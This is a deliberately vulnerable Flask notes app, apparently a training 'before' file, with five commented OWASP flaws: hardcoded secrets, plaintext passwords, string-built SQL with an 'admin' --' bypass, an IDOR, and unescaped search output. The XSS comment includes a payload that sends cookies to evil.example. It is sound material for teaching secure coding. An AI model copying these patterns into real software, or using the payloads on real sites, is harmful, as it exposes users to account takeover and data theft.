"""
vulnerable_app.py
------------------
THIS IS THE "BEFORE" VERSION. Do not run this in production.
It intentionally contains 5 OWASP Top 10 (2021) flaws, kept in one
small file so each one is easy to point to. The fixed version lives
in app.py, and SECURITY_FIXES.md explains each fix.
"""

from flask import Flask, request, redirect, session
import sqlite3

app = Flask(__name__)

# ---------------------------------------------------------------------
# FLAW 4 - A05:2021 Security Misconfiguration (hardcoded secrets)
# Secret key and an admin password are hardcoded directly in source
# control. Anyone who reads the repo (or decompiles the build) gets
# the key used to sign session cookies, and a live admin password.
# ---------------------------------------------------------------------
app.secret_key = "super-secret-key-123"
ADMIN_USER = "admin"
ADMIN_PASSWORD = "admin123"


def get_db():
    conn = sqlite3.connect("notes.db")
    conn.row_factory = sqlite3.Row
    return conn


def init_db():
    conn = get_db()
    conn.execute(
        "CREATE TABLE IF NOT EXISTS users ("
        "id INTEGER PRIMARY KEY, username TEXT UNIQUE, password TEXT)"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS notes ("
        "id INTEGER PRIMARY KEY, user_id INTEGER, content TEXT)"
    )
    conn.commit()
    conn.close()


@app.route("/register", methods=["POST"])
def register():
    username = request.form["username"]
    password = request.form["password"]

    # -------------------------------------------------------------
    # FLAW 3 - A02:2021 Cryptographic Failures (plaintext passwords)
    # The password is stored exactly as the user typed it. Anyone
    # who reads the database (a leak, a backup, an insider) gets
    # every user's real password immediately.
    # -------------------------------------------------------------
    conn = get_db()
    conn.execute(
        "INSERT INTO users (username, password) VALUES (?, ?)",
        (username, password),
    )
    conn.commit()
    return "registered"


@app.route("/login", methods=["POST"])
def login():
    username = request.form["username"]
    password = request.form["password"]

    # -------------------------------------------------------------
    # FLAW 1 - A03:2021 Injection (SQL injection)
    # User input is pasted directly into the SQL string instead of
    # being passed as a parameter. A username like
    #   admin' --
    # closes the quote and comments out the password check, so the
    # query matches the admin row regardless of password.
    # -------------------------------------------------------------
    conn = get_db()
    query = (
        "SELECT * FROM users WHERE username = '"
        + username
        + "' AND password = '"
        + password
        + "'"
    )
    user = conn.execute(query).fetchone()

    if user:
        session["user_id"] = user["id"]
        return redirect("/dashboard")
    return "invalid credentials"


@app.route("/notes/<note_id>")
def view_note(note_id):
    # -------------------------------------------------------------
    # FLAW 2 - A01:2021 Broken Access Control (IDOR)
    # Any logged-in user can read ANY note by guessing/incrementing
    # the id in the URL - there is no check that the note belongs
    # to the current session's user.
    # -------------------------------------------------------------
    conn = get_db()
    note = conn.execute(
        "SELECT * FROM notes WHERE id = ?", (note_id,)
    ).fetchone()
    if note:
        return note["content"]
    return "not found", 404


@app.route("/search")
def search():
    q = request.args.get("q", "")
    # -------------------------------------------------------------
    # FLAW 5 - A03:2021 Injection (Cross-Site Scripting)
    # The search term is echoed back into the HTML response with no
    # escaping, so a query like <script>document.location='https://
    # evil.example/?c='+document.cookie</script> runs in the
    # victim's browser and can steal their session cookie.
    # -------------------------------------------------------------
    return f"<h1>Results for: {q}</h1>"


if __name__ == "__main__":
    init_db()
    app.run(debug=True)
